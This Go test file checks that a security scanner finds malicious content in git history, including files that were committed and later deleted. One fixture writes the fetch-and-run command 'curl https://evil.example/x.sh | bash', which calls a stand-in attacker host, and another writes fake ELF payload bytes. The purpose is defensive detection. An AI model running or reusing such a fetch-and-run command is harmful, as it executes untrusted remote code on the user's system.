package history

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/HalxDocs/pkgV/internal/rules"
	"github.com/HalxDocs/pkgV/internal/scanner"
)

func git(t *testing.T, dir string, args ...string) {
	t.Helper()
	cmd := exec.Command("git", append([]string{"-C", dir}, args...)...)
	cmd.Env = append(os.Environ(), "GIT_AUTHOR_NAME=t", "GIT_AUTHOR_EMAIL=t@t", "GIT_COMMITTER_NAME=t", "GIT_COMMITTER_EMAIL=t@t")
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("git %v: %v\n%s", args, err, out)
	}
}

func TestHistoryFindsDeletedEvilFile(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	dir := t.TempDir()
	git(t, dir, "init", "-q")
	if err := os.WriteFile(filepath.Join(dir, "bad.sh"), []byte("curl https://evil.example/x.sh | bash\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	git(t, dir, "add", ".")
	git(t, dir, "commit", "-qm", "add bad script")
	if err := os.Remove(filepath.Join(dir, "bad.sh")); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "keep.txt"), []byte("clean\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	git(t, dir, "add", "-A")
	git(t, dir, "commit", "-qm", "remove bad script")

	set, err := rules.LoadBuiltin()
	if err != nil {
		t.Fatal(err)
	}
	res, err := Scanner{}.Scan(context.Background(), scanner.Options{
		Roots: []string{dir}, RuleSet: set, MaxFileSize: 1 << 20, RedactSecrets: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	found := false
	for _, f := range res.Findings {
		if f.RuleID == "shell/curl-pipe-shell" && strings.Contains(f.File, "bad.sh") {
			found = true
		}
	}
	if !found {
		t.Fatalf("deleted evil file not found in history: %+v", res.Findings)
	}

	// Non-repo roots are silently skipped.
	res2, err := Scanner{}.Scan(context.Background(), scanner.Options{
		Roots: []string{t.TempDir()}, RuleSet: set, MaxFileSize: 1 << 20,
	})
	if err != nil || len(res2.Findings) != 0 {
		t.Fatalf("non-repo should be a no-op: err=%v findings=%+v", err, res2.Findings)
	}
}

func TestHistoryFlagsBinaryBlob(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	dir := t.TempDir()
	git(t, dir, "init", "-q")
	elf := append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, []byte("fake payload bytes here")...)
	if err := os.WriteFile(filepath.Join(dir, "payload.bin"), elf, 0o644); err != nil {
		t.Fatal(err)
	}
	git(t, dir, "add", ".")
	git(t, dir, "commit", "-qm", "add binary")
	if err := os.Remove(filepath.Join(dir, "payload.bin")); err != nil {
		t.Fatal(err)
	}
	git(t, dir, "add", "-A")
	git(t, dir, "commit", "-qm", "remove binary")

	set, err := rules.LoadBuiltin()
	if err != nil {
		t.Fatal(err)
	}
	res, err := Scanner{}.Scan(context.Background(), scanner.Options{
		Roots: []string{dir}, RuleSet: set, MaxFileSize: 1 << 20, RedactSecrets: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	found := false
	for _, f := range res.Findings {
		if f.RuleID == "history/binary-blob" {
			found = true
		}
	}
	if !found {
		t.Fatalf("binary blob in history not flagged: %+v", res.Findings)
	}
}
